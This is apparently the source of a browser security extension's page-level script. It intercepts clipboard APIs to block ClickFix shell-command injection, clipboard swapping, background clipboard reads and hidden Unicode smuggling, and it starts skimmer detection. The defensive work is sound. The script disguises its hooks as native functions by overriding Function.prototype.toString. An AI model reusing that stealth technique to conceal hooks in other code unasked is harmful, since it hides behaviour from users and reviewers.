import { analyzeClipboardPayload, analyzeClipboardSwap } from '../detection/clickfix';
import {
  analyzeOverlay,
  hasClickFixPageCues,
  hasDeceptiveHardwareText,
  hasDeceptiveMediaCaptureText,
  hasDeceptiveNotificationText,
  hasHostageLockerPageCues
} from '../detection/fake-overlay';
import {
  analyzeLocalNetworkProbe,
  analyzeSaveFilePickerRequest,
  detectDangerousProtocol,
  isHiddenAutofillTrap,
  isLocalOrPrivateHost,
  sanitizeCopySmuggling,
  shouldBlockComputeHijacking
} from '../detection/runtime-2026';
import {
  evaluateZeroPlaintextExfiltration,
  extractBaseHrefFromHtml,
  extractMetaRefreshUrl,
  extractSubresourceUrlsFromHtml,
  extractUrlsFromCssValue,
  extractUrlsFromSpeculationRules,
  extractUrlsFromSrcset,
  hasCrossSiteCallerInStack,
  inspectWebRtcIceExfiltration,
  isBenignFirstPartyCdnMediaGet,
  isCredentialStorageKey,
  isSensitiveFieldMetadata,
  type FieldMetadata
} from '../detection/skimmer';
import { getRegistrableDomain, isSameSite } from '../shared/domain';
import { normalizeBrowserLangToLocale, pick } from '../shared/i18n';
import type { MainToIsolatedPayload, ResolvedLocale, RiskSignal } from '../shared/types';

(() => {
  // =========================================================================
  // 0. Self-Protection Layer: Primordial Intrinsic Caching, V8 Stack-Blinding
  //    Immunity & Native `Function.prototype.toString` Hook Cloaking
  // =========================================================================
  const SafeURL = window.URL;
  const SafeDateNow = Date.now.bind(Date);
  const SafeError = window.Error as ErrorConstructor & {
    stackTraceLimit?: number;
    prepareStackTrace?: unknown;
  };
  const SafeJsonParse = JSON.parse;
  const SafeJsonStringify = JSON.stringify;
  const SafeHasOwn = Object.prototype.hasOwnProperty;
  const SafeFnCall = Function.prototype.call;

  // Safe property reader for sandboxed iframes (lacking `allow-same-origin`) where accessing
  // restricted getters like `navigator.serviceWorker` or `window.cookieStore` throws `SecurityError`.
  function safeProp<T>(obj: unknown, key: string): T | undefined {
    if (!obj) return undefined;
    try {
      return (obj as Record<string, T>)[key];
    } catch {
      return undefined;
    }
  }

  const nativeSignatureMap = new WeakMap<Function, string>();
  const realmFnProto = (() => {}).constructor.prototype as Function;
  const origFnToString = realmFnProto.toString;
  let sharedCloakedToString: ((this: Function) => string) | null = null;
  try {
    const cloakedToString = function (this: Function): string {
      if (typeof this === 'function') {
        const spoofed = nativeSignatureMap.get(this);
        if (spoofed !== undefined) return spoofed;
      }
      return origFnToString.call(this);
    };
    sharedCloakedToString = cloakedToString;
    nativeSignatureMap.set(cloakedToString, 'function toString() { [native code] }');
    Object.defineProperty(realmFnProto, 'toString', {
      configurable: true,
      writable: true,
      enumerable: false,
      value: cloakedToString
    });
    if (typeof Function !== 'undefined' && Function.prototype !== realmFnProto) {
      Object.defineProperty(Function.prototype, 'toString', {
        configurable: true,
        writable: true,
        enumerable: false,
        value: cloakedToString
      });
    }
  } catch {
    // Ignore if environment freezes Function.prototype
  }

  function cloakAsNative<T extends Function>(fn: T, nativeName: string): T {
    try {
      nativeSignatureMap.set(fn, `function ${nativeName}() { [native code] }`);
    } catch {
      // Ignore
    }
    return fn;
  }

  // Defeats hostile page scripts setting `Error.stackTraceLimit = 0`, `Error.prepareStackTrace = () => ''`,
  // OR tampering with `Object.prototype.hasOwnProperty` to hide their custom `prepareStackTrace`!
  function getAuthenticCallStack(): string {
    const hadCustomPrepare = SafeFnCall.call(SafeHasOwn, SafeError, 'prepareStackTrace');
    const savedPrepare = SafeError.prepareStackTrace;
    const savedLimit = SafeError.stackTraceLimit;
    try {
      if (hadCustomPrepare) {
        delete (SafeError as unknown as Record<string, unknown>).prepareStackTrace;
      }
      if (typeof savedLimit !== 'number' || savedLimit < 16) {
        SafeError.stackTraceLimit = 16;
      }
      return String(new SafeError().stack || '');
    } catch {
      return '';
    } finally {
      try {
        if (hadCustomPrepare) {
          SafeError.prepareStackTrace = savedPrepare;
        }
        if (savedLimit !== undefined) {
          SafeError.stackTraceLimit = savedLimit;
        }
      } catch {
        // Ignore
      }
    }
  }

  const INIT_ATTR = 'data-bg-init';

  // Read & immediately remove the one-time randomized channel + cryptographic nonce before any page script executes!
  const rootEl = document.documentElement;
  const rawInit = rootEl ? rootEl.getAttribute(INIT_ATTR) || '' : '';
  if (rootEl && rawInit) {
    rootEl.removeAttribute(INIT_ATTR);
  }
  const [signalEventName = '', configEventName = '', authNonce = '', initLocale = ''] = rawInit.split('|');

  const cfg: {
    enabled: boolean;
    trustedSite: boolean;
    locale: ResolvedLocale;
    overlayHijack: boolean;
    clipboardGuard: boolean;
    downloadGate: boolean;
    skimmerGuard: boolean;
    tokenExfilWarn: boolean;
    runtimeIsolation: boolean;
  } = {
    enabled: true,
    trustedSite: false,
    locale:
      initLocale === 'en' || initLocale === 'zh_TW'
        ? initLocale
        : normalizeBrowserLangToLocale(typeof navigator !== 'undefined' ? navigator.language : 'zh-TW'),
    overlayHijack: true,
    clipboardGuard: true,
    downloadGate: true,
    skimmerGuard: true,
    tokenExfilWarn: true,
    runtimeIsolation: true
  };

  let localTabRiskScore = 0;

  if (authNonce && configEventName) {
    window.addEventListener(
      configEventName,
      (ev: Event) => {
        ev.stopImmediatePropagation();
        const detail = (ev as CustomEvent).detail;
        if (!detail || detail.nonce !== authNonce) return;
        if (detail.config && typeof detail.config === 'object') {
          const next = detail.config as Record<string, unknown>;
          if (typeof next.enabled === 'boolean') cfg.enabled = next.enabled;
          if (typeof next.trustedSite === 'boolean') cfg.trustedSite = next.trustedSite;
          if (next.locale === 'en' || next.locale === 'zh_TW') cfg.locale = next.locale;
          if (typeof next.overlayHijack === 'boolean') cfg.overlayHijack = next.overlayHijack;
          if (typeof next.clipboardGuard === 'boolean') cfg.clipboardGuard = next.clipboardGuard;
          if (typeof next.downloadGate === 'boolean') cfg.downloadGate = next.downloadGate;
          if (typeof next.skimmerGuard === 'boolean') cfg.skimmerGuard = next.skimmerGuard;
          if (typeof next.tokenExfilWarn === 'boolean') cfg.tokenExfilWarn = next.tokenExfilWarn;
          if (typeof next.runtimeIsolation === 'boolean') cfg.runtimeIsolation = next.runtimeIsolation;
        }
        if (typeof detail.tabRiskScore === 'number') {
          localTabRiskScore = Math.max(localTabRiskScore, detail.tabRiskScore);
        }
      },
      true
    );
  }

  const origDispatch = window.dispatchEvent.bind(window);
  const OrigCustomEvent = window.CustomEvent;
  const origFreeze = Object.freeze;

  function emitSignal(signal: Omit<RiskSignal, 'timestamp'>): void {
    if (!cfg.enabled || cfg.trustedSite || !authNonce || !signalEventName) return;
    // Purely passive observational / allowed-copy notices (`BLOB_OR_SCRIPT_DOWNLOAD`, `FINGERPRINT_BURST`, `TOKEN_EXFIL`, or `actionTaken === 'warned'`)
    // must NOT inflate `localTabRiskScore` into blocking legitimate `webkitdirectory` / WebHID / showDirectoryPicker / getUserMedia / PointerLock!
    if (
      signal.type !== 'BLOB_OR_SCRIPT_DOWNLOAD' &&
      signal.type !== 'FINGERPRINT_BURST' &&
      signal.type !== 'TOKEN_EXFIL' &&
      signal.actionTaken !== 'warned'
    ) {
      localTabRiskScore = Math.min(100, localTabRiskScore + (signal.score || 20));
    }
    const payload: MainToIsolatedPayload = origFreeze({
      nonce: authNonce,
      signal: origFreeze({ ...signal })
    });
    try {
      origDispatch(new OrigCustomEvent(signalEventName, { detail: payload }));
    } catch {
      // Ignore
    }
  }

  function isActive(flag: keyof typeof cfg): boolean {
    return cfg.enabled && !cfg.trustedSite && Boolean(cfg[flag]);
  }

  function samplePageTextFast(maxLen = 5000): string {
    const body = document.body;
    if (!body) return '';

    const chunks: string[] = [];
    let len = 0;
    const pushChunk = (raw: string | null | undefined): void => {
      if (!raw || len >= maxLen) return;
      const trimmed = raw.trim();
      if (!trimmed) return;
      const slice = trimmed.slice(0, maxLen - len);
      chunks.push(slice);
      len += slice.length + 1;
    };

    const isElementVisible = (el: Element): boolean => {
      if ((el as HTMLElement).hidden) return false;
      if (el instanceof HTMLElement && el.style?.display === 'none') return false;
      try {
        const st = window.getComputedStyle(el);
        return st.display !== 'none' && st.visibility !== 'hidden';
      } catch {
        return true;
      }
    };

    // 1. Prioritize active visible modals/dialogs and trailing visible non-script/style body children
    //    (where React Portals and dynamically appended deceptive overlays/lures live!)
    const modals = body.querySelectorAll?.('dialog[open], [role="dialog"], [aria-modal="true"]');
    if (modals && modals.length > 0) {
      const mLimit = Math.min(modals.length, 6);
      for (let i = 0; i < mLimit && len < maxLen; i++) {
        if (isElementVisible(modals[i])) {
          pushChunk(modals[i].textContent);
        }
      }
    }

    const children = body.children;
    if (children && children.length > 0) {
      const total = children.length;
      const tailStart = Math.max(0, total - 6);
      for (let i = total - 1; i >= tailStart && len < maxLen; i--) {
        const el = children[i];
        const tag = el.tagName;
        if (tag === 'SCRIPT' || tag === 'STYLE' || tag === 'NOSCRIPT' || tag === 'TEMPLATE') continue;
        if (!isElementVisible(el)) continue;
        pushChunk(el.textContent);
      }
      for (let i = 0; i < tailStart && len < maxLen; i++) {
        const el = children[i];
        const tag = el.tagName;
        if (tag === 'SCRIPT' || tag === 'STYLE' || tag === 'NOSCRIPT' || tag === 'TEMPLATE') continue;
        if (!isElementVisible(el)) continue;
        pushChunk(el.textContent);
      }
      return chunks.join(' ');
    }

    return (body.textContent || '').slice(0, maxLen);
  }

  // =========================================================================
  // 1. Pure Behavioral Clipboard Guard:
  //    - Shell/Interpreter Command Injection (ClickFix)
  //    - Silent Clipboard Identifier Swapping
  //    - Unauthorized Background Clipboard Reading
  //    - Hidden Unicode Control / Bidi Smuggling Sanitizer
  // =========================================================================
  const PASTE_UI_HINT_REGEX = /(\b(?:paste|clipboard)\b|貼上|剪貼簿)/i;
  let lastPasteGestureAt = 0;
  let lastCopyGestureAt = 0;
  document.addEventListener('paste', () => {
    lastPasteGestureAt = SafeDateNow();
  }, true);
  document.addEventListener('copy', () => {
    lastCopyGestureAt = SafeDateNow();
  }, true);
  document.addEventListener('cut', () => {
    lastCopyGestureAt = SafeDateNow();
  }, true);
  document.addEventListener(
    'keydown',
    (ev: KeyboardEvent) => {
      if (!ev.isTrusted) return;
      if (((ev.ctrlKey || ev.metaKey) && (ev.key === 'v' || ev.key === 'V')) || (ev.shiftKey && ev.key === 'Insert')) {
        lastPasteGestureAt = SafeDateNow();
      } else if (
        ((ev.ctrlKey || ev.metaKey) && (ev.key === 'c' || ev.key === 'C' || ev.key === 'x' || ev.key === 'X')) ||
        (ev.ctrlKey && ev.key === 'Insert')
      ) {
        lastCopyGestureAt = SafeDateNow();
      }
    },
    true
  );
  document.addEventListener(
    'pointerdown',
    (ev: PointerEvent) => {
      if (!ev.isTrusted || !(ev.target instanceof Element)) return;
      const ctrl =
        ev.target.closest('button, [role="button"], [role="menuitem"], [role="option"], li, a, [data-testid]') ||
        ev.target;
      const shortText = (ctrl.textContent || '').trim();
      const hint = `${ctrl.id || ''} ${ctrl.getAttribute('aria-label') || ''} ${ctrl.getAttribute('title') || ''} ${ctrl.getAttribute('data-testid') || ''} ${shortText.length <= 48 ? shortText : ''}`;
      if (PASTE_UI_HINT_REGEX.test(hint)) {
        lastPasteGestureAt = SafeDateNow();
      }
    },
    true
  );

  document.addEventListener('copy', (ev: ClipboardEvent) => {
    if (!isActive('clipboardGuard') || !ev.clipboardData) return;
    const selected = window.getSelection ? String(window.getSelection() || '') : '';
    if (!selected || selected.length < 4) return;
    const san = sanitizeCopySmuggling(selected);
    if (san.hasSmuggling) {
      ev.clipboardData.setData('text/plain', san.cleanedText);
      ev.preventDefault();
      emitSignal({
        type: 'COPY_SMUGGLING',
        score: 45,
        severity: 'medium',
        title: pick(
          cfg.locale,
          '已自動淨化複製文字中的隱藏控制字元',
          'Silently stripped hidden Unicode control characters from copied text'
        ),
        summary: pick(
          cfg.locale,
          `偵測到複製內容夾藏 ${san.removedCount} 個肉眼不可見的隱藏控制字元，已自動清除並保留乾淨文字。`,
          `Removed ${san.removedCount} invisible Unicode control/bidi characters hidden inside copied text while keeping visible text intact.`
        ),
        technicalDetail: `Sanitized copy selection: ${san.indicators.join(', ')}`,
        actionTaken: 'blocked',
        silentUi: true
      });
    }
  });

  function evaluateAndSanitizeOutgoingClipboard(rawText: string): { allowed: boolean; finalText: string } {
    if (!isActive('clipboardGuard')) return { allowed: true, finalText: rawText };

    const userSelectedText = window.getSelection ? String(window.getSelection() || '') : '';
    const isActiveSelectionCopy =
      lastCopyGestureAt === 0 || SafeDateNow() - lastCopyGestureAt <= 1500;

    // A. Behavioral Clipboard Swapping (selected identifier A during copy gesture, script tries to write identifier B)
    //    Ignore stale selections left behind earlier on the page when dragging cards (`dragstart`) or clicking a separate row's Copy button!
    if (isActiveSelectionCopy && userSelectedText) {
      const swapRes = analyzeClipboardSwap(userSelectedText, rawText, cfg.locale);
      if (swapRes.isSwapped) {
        emitSignal({
          type: 'CLIPBOARD_SWAP',
          score: swapRes.score,
          severity: 'high',
          title: swapRes.title,
          summary: swapRes.summary,
          technicalDetail: swapRes.technicalDetail,
          actionTaken: 'blocked'
        });
        return { allowed: false, finalText: '' };
      }
    }

    // B. Silent Hidden Unicode Control / Bidi Sanitizer
    let text = rawText;
    const san = sanitizeCopySmuggling(text);
    if (san.hasSmuggling) {
      text = san.cleanedText;
      emitSignal({
        type: 'COPY_SMUGGLING',
        score: 45,
        severity: 'medium',
        title: pick(
          cfg.locale,
          '已自動淨化剪貼簿中的隱藏控制字元',
          'Silently stripped hidden Unicode control characters from clipboard'
        ),
        summary: pick(
          cfg.locale,
          `已自動移除 ${san.removedCount} 個不可見的 Unicode 隱藏控制字元。`,
          `Automatically removed ${san.removedCount} invisible Unicode control characters.`
        ),
        technicalDetail: `Sanitized programmatic copy: ${san.indicators.join(', ')}`,
        actionTaken: 'blocked',
        silentUi: true
      });
    }

    // C. Malicious Shell / Interpreter Command Injection
    const pageText = samplePageTextFast(5000);
    const trimmedCandidate = text.trim();
    let visibleInCleanCodeBlock = false;
    if (trimmedCandidate.length >= 8 && document.body) {
      const checkCodeContainerVisible = (block: HTMLElement): boolean => {
        const blockText = (block.textContent || '').trim();
        if (!blockText || !blockText.includes(trimmedCandidate)) return false;
        const style = window.getComputedStyle(block);
        const rect = block.getBoundingClientRect();
        return (
          style.display !== 'none' &&
          style.visibility !== 'hidden' &&
          parseFloat(style.opacity || '1') >= 0.5 &&
          rect.width >= 40 &&
          rect.height >= 14
        );
      };

      const preAndEditors = document.body.querySelectorAll(
        'pre, .cm-content, .monaco-editor, .ace_editor, textarea[readonly]'
      );
      const maxPrimary = Math.min(preAndEditors.length, 80);
      for (let i = 0; i < maxPrimary; i++) {
        if (checkCodeContainerVisible(preAndEditors[i] as HTMLElement)) {
          visibleInCleanCodeBlock = true;
          break;
        }
      }
      if (!visibleInCleanCodeBlock) {
        const codeTags = document.body.querySelectorAll('code');
        const maxCodes = Math.min(codeTags.length, 80);
        for (let i = 0; i < maxCodes; i++) {
          if (checkCodeContainerVisible(codeTags[i] as HTMLElement)) {
            visibleInCleanCodeBlock = true;
            break;
          }
        }
      }
    }
    const res = analyzeClipboardPayload(
      text,
      {
        userSelectedText,
        pageHasCommandExecutionCue: hasClickFixPageCues(pageText),
        visibleInCleanCodeBlock
      },
      cfg.locale
    );
    if (!res.suspicious) return { allowed: true, finalText: text };

    if (res.shouldBlock) {
      emitSignal({
        type: 'CLICKFIX_CLIPBOARD',
        score: res.score,
        severity: 'high',
        title: pick(
          cfg.locale,
          '已阻斷惡意系統指令寫入剪貼簿',
          'Blocked Malicious System Command Clipboard Injection'
        ),
        summary:
          res.reasons[0] ||
          pick(
            cfg.locale,
            '網站試圖將危險的系統指令寫入剪貼簿，請勿開啟執行視窗或終端機貼上。',
            'Website attempted to write a dangerous OS shell command to your clipboard. Do not paste it into Run or Terminal.'
          ),
        technicalDetail: `Indicators: ${res.matchedIndicators.join(', ')} | Length: ${text.length}`,
        actionTaken: 'blocked'
      });
      return { allowed: false, finalText: '' };
    }

    emitSignal({
      type: 'CLICKFIX_CLIPBOARD',
      score: 40,
      severity: 'medium',
      title: pick(cfg.locale, '剪貼簿包含遠端腳本執行指令', 'Clipboard contains remote shell script command'),
      summary: pick(
        cfg.locale,
        '剛複製的內容包含可執行腳本指令，於終端機貼上前請確認來源。',
        'Copied text contains an executable shell pipeline. Verify its source before pasting into a terminal.'
      ),
      technicalDetail: `Indicators: ${res.matchedIndicators.join(', ')} | Length: ${text.length}`,
      actionTaken: 'warned',
      silentUi: true
    });
    return { allowed: true, finalText: text };
  }

  if (typeof DataTransfer !== 'undefined' && DataTransfer.prototype.setData) {
    const origSetData = DataTransfer.prototype.setData;
    try {
      DataTransfer.prototype.setData = cloakAsNative(function (this: DataTransfer, format: string, data: string): void {
        if (/text/i.test(format || '')) {
          const check = evaluateAndSanitizeOutgoingClipboard(String(data ?? ''));
          if (!check.allowed) return;
          return origSetData.call(this, format, check.finalText);
        }
        return origSetData.call(this, format, data);
      }, 'setData');
    } catch {
      // Ignore
    }
  }

  const navClipboard = safeProp<Clipboard>(navigator, 'clipboard');
  if (navClipboard) {
    const origWriteText = navClipboard.writeText?.bind(navClipboard);
    if (origWriteText) {
      try {
        navClipboard.writeText = cloakAsNative(function (text: string): Promise<void> {
          const check = evaluateAndSanitizeOutgoingClipboard(String(text ?? ''));
          if (!check.allowed) {
            return Promise.reject(new DOMException('Blocked by Basalt Clipboard Guard', 'NotAllowedError'));
          }
          return origWriteText(check.finalText);
        }, 'writeText');
      } catch {
        // Ignore
      }
    }

    // Intercept `navigator.clipboard.write([new ClipboardItem(...)])` Blob writes
    const origWrite = navClipboard.write?.bind(navClipboard);
    if (origWrite) {
      try {
        navClipboard.write = cloakAsNative(async function (items: ClipboardItems): Promise<void> {
          if (!isActive('clipboardGuard') || !Array.isArray(items)) {
            return origWrite(items);
          }
          let mutatedText: string | null = null;
          for (const item of items) {
            if (!item || !Array.isArray(item.types)) continue;
            for (const mime of item.types) {
              if (/^text\/(plain|html)/i.test(mime)) {
                const blob = await item.getType(mime);
                const raw = await blob.text();
                const check = evaluateAndSanitizeOutgoingClipboard(raw);
                if (!check.allowed) {
                  throw new DOMException('Blocked by Basalt Clipboard Guard', 'NotAllowedError');
                }
                if (mime === 'text/plain' && check.finalText !== raw) {
                  mutatedText = check.finalText;
                }
              }
            }
          }
          if (mutatedText !== null && origWriteText) {
            return origWriteText(mutatedText);
          }
          return origWrite(items);
        }, 'write');
      } catch {
        // Ignore
      }
    }

    const origReadText = navClipboard.readText?.bind(navClipboard);
    if (origReadText) {
      try {
        navClipboard.readText = cloakAsNative(function (): Promise<string> {
          if (isActive('clipboardGuard') && SafeDateNow() - lastPasteGestureAt > 5000) {
            emitSignal({
              type: 'CLIPBOARD_SNOOP',
              score: 55,
              severity: 'medium',
              title: pick(
                cfg.locale,
                '已靜默攔截網頁未經授權讀取剪貼簿',
                'Silently blocked unauthorized background clipboard read'
              ),
              summary: pick(
                cfg.locale,
                '此網頁在沒有執行貼上動作的情況下試圖私自讀取剪貼簿，已自動阻斷。',
                'Website attempted to read your clipboard without an active paste gesture and was blocked.'
              ),
              technicalDetail: 'Blocked navigator.clipboard.readText() outside user paste gesture',
              actionTaken: 'blocked',
              silentUi: true
            });
            return Promise.reject(new DOMException('Blocked by Basalt Clipboard Guard', 'NotAllowedError'));
          }
          return origReadText();
        }, 'readText');
      } catch {
        // Ignore
      }
    }

    // Close Async Clipboard `navigator.clipboard.read()` bypass (reads text/HTML/image ClipboardItems without a paste gesture)
    const origRead = navClipboard.read?.bind(navClipboard);
    if (origRead) {
      try {
        navClipboard.read = cloakAsNative(function (): Promise<ClipboardItems> {
          if (isActive('clipboardGuard') && SafeDateNow() - lastPasteGestureAt > 5000) {
            emitSignal({
              type: 'CLIPBOARD_SNOOP',
              score: 55,
              severity: 'medium',
              title: pick(
                cfg.locale,
                '已靜默攔截網頁未經授權讀取剪貼簿（ClipboardItem）',
                'Silently blocked unauthorized background clipboard.read()'
              ),
              summary: pick(
                cfg.locale,
                '此網頁在沒有執行貼上動作的情況下試圖透過 clipboard.read() 私自讀取剪貼簿內容，已自動阻斷。',
                'Website attempted to read your clipboard via clipboard.read() without an active paste gesture and was blocked.'
              ),
              technicalDetail: 'Blocked navigator.clipboard.read() outside user paste gesture',
              actionTaken: 'blocked',
              silentUi: true
            });
            return Promise.reject(new DOMException('Blocked by Basalt Clipboard Guard', 'NotAllowedError'));
          }
          return origRead();
        }, 'read');
      } catch {
        // Ignore
      }
    }
  }

  type SensitiveControlElement = HTMLInputElement | HTMLTextAreaElement;

  function isTextControlElement(el: unknown): el is SensitiveControlElement {
    return (
      (typeof HTMLInputElement !== 'undefined' && el instanceof HTMLInputElement) ||
      (typeof HTMLTextAreaElement !== 'undefined' && el instanceof HTMLTextAreaElement)
    );
  }

  function extractFieldMeta(el: SensitiveControlElement): FieldMetadata {
    return {
      type: el.getAttribute('type') || el.type || '',
      autocomplete: el.getAttribute('autocomplete') || '',
      name: el.name || '',
      id: el.id || '',
      placeholder: el.placeholder || '',
      ariaLabel: el.getAttribute('aria-label') || ''
    };
  }

  const origExecCommand = document.execCommand?.bind(document);
  if (origExecCommand) {
    try {
      document.execCommand = cloakAsNative(function (commandId: string, showUI?: boolean, value?: string): boolean {
        if (commandId && commandId.toLowerCase() === 'copy') {
          const active = document.activeElement as HTMLInputElement | HTMLTextAreaElement | null;
          // Never read .value of any sensitive password/payment/seed-phrase control!
          if (isTextControlElement(active) && isSensitiveFieldMetadata(extractFieldMeta(active))) {
            return origExecCommand(commandId, showUI, value);
          }
          const copiedText =
            (active && typeof active.value === 'string' && active.value) ||
            (window.getSelection ? String(window.getSelection() || '') : '');
          if (copiedText) {
            const check = evaluateAndSanitizeOutgoingClipboard(copiedText);
            if (!check.allowed) return false;
          }
        }
        return origExecCommand(commandId, showUI, value);
      }, 'execCommand');
    } catch {
      // Ignore
    }
  }

  // =========================================================================
  // 2. 100% Zero-Plaintext Data Exfiltration & Local Network Boundary Guards
  //    - NEVER reads or stores a single character of passwords, cards, cookies,
  //      localStorage values, or fetch/XHR/WebSocket request bodies.
  //    - Detects skimmers purely via DOM getter timing, call-stack origin taint,
  //      hidden autofill geometry, and cross-site transmission boundaries.
  // =========================================================================
  const populatedSensitiveInputs = new WeakSet<SensitiveControlElement>();
  const directReadsSinceInput = new WeakMap<SensitiveControlElement, number>();
  let hasPopulatedSensitiveOnPage = false;
  let hasSecretBeenReadOrKeylogged = false;
  let hasCrossSiteKeyloggerTaint = false;
  let lastPageExitOrHideAt = 0;
  let lastDirectSecretDomReadAt = 0;
  let lastRelayedSecretReadAt = 0;
  let lastCrossSiteSecretReadAt = 0;
  let lastSensitiveInputEventAt = 0;
  let lastHiddenAutofillTrapAt = 0;
  let lastCredentialStorageReadAt = 0;
  let autofillTrapReported = false;
  const probedLocalTargets = new Set<string>();
  const reportedTokenHosts = new Set<string>();
  const preSecretAppBundleDomains = new Set<string>();
  const preSecretObservedDomains = new Set<string>();
  const taintedCrossSiteCallerDomains = new Map<string, number>();

  const SRI_HASH_PREFIX_REGEX = /^sha(?:256|384|512)-[A-Za-z0-9+/=_-]{32,}/;
  const STACK_HTTP_URL_REGEX = /https?:\/\/[^\s):]+/gi;
  const APP_STATIC_CHUNK_PATH_REGEX =
    /\.(?:m?js|css|wasm|json|map|woff2?|ttf|otf|jpe?g|png|webp|avif|heic|svg|ico|mp4|m4s|webm|m3u8|mp3|aac|ogg)$/i;

  function refreshPreSecretAppBundleDomains(): void {
    if (hasSecretBeenReadOrKeylogged || hasPopulatedSensitiveOnPage) return;
    const domainCounts = new Map<string, number>();
    try {
      const scripts = document.scripts;
      const sLimit = scripts ? Math.min(scripts.length, 250) : 0;
      for (let i = 0; i < sLimit; i++) {
        const rawSrc = scripts[i].getAttribute('src') || scripts[i].src || '';
        if (!rawSrc) continue;
        try {
          const p = new SafeURL(rawSrc, document.baseURI || location.href);
          if ((p.protocol === 'http:' || p.protocol === 'https:') && !isSameSite(location.href, p.href)) {
            const dom = getRegistrableDomain(p.hostname);
            if (dom) domainCounts.set(dom, (domainCounts.get(dom) || 0) + 1);
          }
        } catch {
          // Ignore
        }
      }
      const links = document.querySelectorAll?.(
        'link[rel="stylesheet"][href], link[rel="modulepreload"][href], link[rel="preload"][as="script"][href]'
      );
      if (links) {
        for (let i = 0; i < Math.min(links.length, 120); i++) {
          const href = links[i].getAttribute('href') || '';
          if (!href) continue;
          try {
            const p = new SafeURL(href, document.baseURI || location.href);
            if ((p.protocol === 'http:' || p.protocol === 'https:') && !isSameSite(location.href, p.href)) {
              const dom = getRegistrableDomain(p.hostname);
              if (dom) domainCounts.set(dom, (domainCounts.get(dom) || 0) + 1);
            }
          } catch {
            // Ignore
          }
        }
      }
      for (const [dom, count] of domainCounts.entries()) {
        if (count >= 3 && preSecretAppBundleDomains.size < 16) {
          preSecretAppBundleDomains.add(dom);
        }
      }
      // Also harvest pre-declared `<link rel="preconnect|dns-prefetch">` and already-loaded
      // initial HTML resource domains BEFORE any sensitive field is ever touched or populated.
      const hints = document.querySelectorAll?.(
        'link[rel~="preconnect"][href], link[rel~="dns-prefetch"][href]'
      );
      if (hints) {
        for (let i = 0; i < Math.min(hints.length, 60) && preSecretObservedDomains.size < 48; i++) {
          const href = hints[i].getAttribute('href') || '';
          if (!href) continue;
          try {
            const p = new SafeURL(href, document.baseURI || location.href);
            if ((p.protocol === 'http:' || p.protocol === 'https:') && !isSameSite(location.href, p.href)) {
              const dom = getRegistrableDomain(p.hostname);
              if (dom) preSecretObservedDomains.add(dom);
            }
          } catch {
            // Ignore
          }
        }
      }
      if (typeof performance !== 'undefined' && typeof performance.getEntriesByType === 'function') {
        const entries = performance.getEntriesByType('resource');
        const eLimit = Math.min(entries.length, 150);
        for (let i = 0; i < eLimit && preSecretObservedDomains.size < 48; i++) {
          const name = entries[i]?.name || '';
          if (!name || (!name.startsWith('http://') && !name.startsWith('https://'))) continue;
          try {
            const p = new SafeURL(name);
            if (!isSameSite(location.href, p.href)) {
              const dom = getRegistrableDomain(p.hostname);
              if (dom) preSecretObservedDomains.add(dom);
            }
          } catch {
            // Ignore
          }
        }
      }
    } catch {
      // Ignore
    }
  }

  /**
   * Distinguishes untrusted third-party cross-site script callers from the page's own
   * cryptographically SRI-pinned bundles or multi-chunk application static bundle CDNs.
   */
  function findUntrustedCrossSiteCallerDomains(stack: string): string[] {
    if (!hasCrossSiteCallerInStack(stack, location.href)) return [];
    const matches = stack.match(STACK_HTTP_URL_REGEX);
    if (!matches) return [];

    refreshPreSecretAppBundleDomains();

    const sriOrigins = new Set<string>();
    const docBundleCounts = new Map<string, number>();

    try {
      const scripts = document.scripts;
      const limit = scripts ? Math.min(scripts.length, 250) : 0;
      for (let i = 0; i < limit; i++) {
        const s = scripts[i];
        const rawSrc = s.getAttribute('src') || s.src || '';
        if (!rawSrc) continue;
        let parsed: URL;
        try {
          parsed = new SafeURL(rawSrc, document.baseURI || location.href);
        } catch {
          continue;
        }
        if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') continue;
        const integrity = (s.getAttribute('integrity') || '').trim();
        if (integrity && SRI_HASH_PREFIX_REGEX.test(integrity)) {
          sriOrigins.add(parsed.origin);
        }
        if (!isSameSite(location.href, parsed.href)) {
          const dom = getRegistrableDomain(parsed.hostname);
          if (dom) docBundleCounts.set(dom, (docBundleCounts.get(dom) || 0) + 1);
        }
      }

      const preloads = document.querySelectorAll?.('link[rel="preload"][as="script"][integrity], link[rel="modulepreload"][integrity]');
      if (preloads) {
        for (let i = 0; i < Math.min(preloads.length, 60); i++) {
          const lnk = preloads[i];
          const href = lnk.getAttribute('href') || '';
          const integrity = (lnk.getAttribute('integrity') || '').trim();
          if (href && SRI_HASH_PREFIX_REGEX.test(integrity)) {
            try {
              sriOrigins.add(new SafeURL(href, document.baseURI || location.href).origin);
            } catch {
              // Ignore
            }
          }
        }
      }
    } catch {
      // Ignore DOM inspection errors
    }

    const untrustedDomains: string[] = [];
    for (const rawUrl of matches) {
      if (isSameSite(location.href, rawUrl)) continue;
      let callerParsed: URL;
      try {
        callerParsed = new SafeURL(rawUrl);
      } catch {
        untrustedDomains.push('unknown');
        continue;
      }
      if (sriOrigins.has(callerParsed.origin)) continue;
      const callerDom = getRegistrableDomain(callerParsed.hostname);
      if (callerDom && (preSecretAppBundleDomains.has(callerDom) || (docBundleCounts.get(callerDom) || 0) >= 3)) {
        continue;
      }
      untrustedDomains.push(callerDom || callerParsed.hostname);
    }
    return untrustedDomains;
  }

  function recordUntrustedCallerTaint(stack: string, now: number): boolean {
    const domains = findUntrustedCrossSiteCallerDomains(stack);
    if (domains.length === 0) return false;
    lastCrossSiteSecretReadAt = now;
    for (const d of domains) {
      if (taintedCrossSiteCallerDomains.size < 32) {
        taintedCrossSiteCallerDomains.set(d, now);
      }
    }
    return true;
  }

  function getDeepActiveInput(): SensitiveControlElement | null {
    let cur: Element | null = document.activeElement;
    let depth = 0;
    while (cur && cur.shadowRoot && cur.shadowRoot.activeElement && depth < 5) {
      cur = cur.shadowRoot.activeElement;
      depth++;
    }
    return isTextControlElement(cur) ? cur : null;
  }

  const NON_SECRET_CONTROL_KEY_NAMES = new Set([
    'Shift', 'ShiftLeft', 'ShiftRight',
    'Control', 'ControlLeft', 'ControlRight',
    'Alt', 'AltLeft', 'AltRight', 'AltGraph',
    'Meta', 'MetaLeft', 'MetaRight', 'OS',
    'Tab', 'Escape', 'Enter', 'CapsLock', 'NumLock', 'ScrollLock',
    'ArrowUp', 'ArrowDown', 'ArrowLeft', 'ArrowRight',
    'Home', 'End', 'PageUp', 'PageDown', 'Unidentified', 'Process', 'Dead'
  ]);
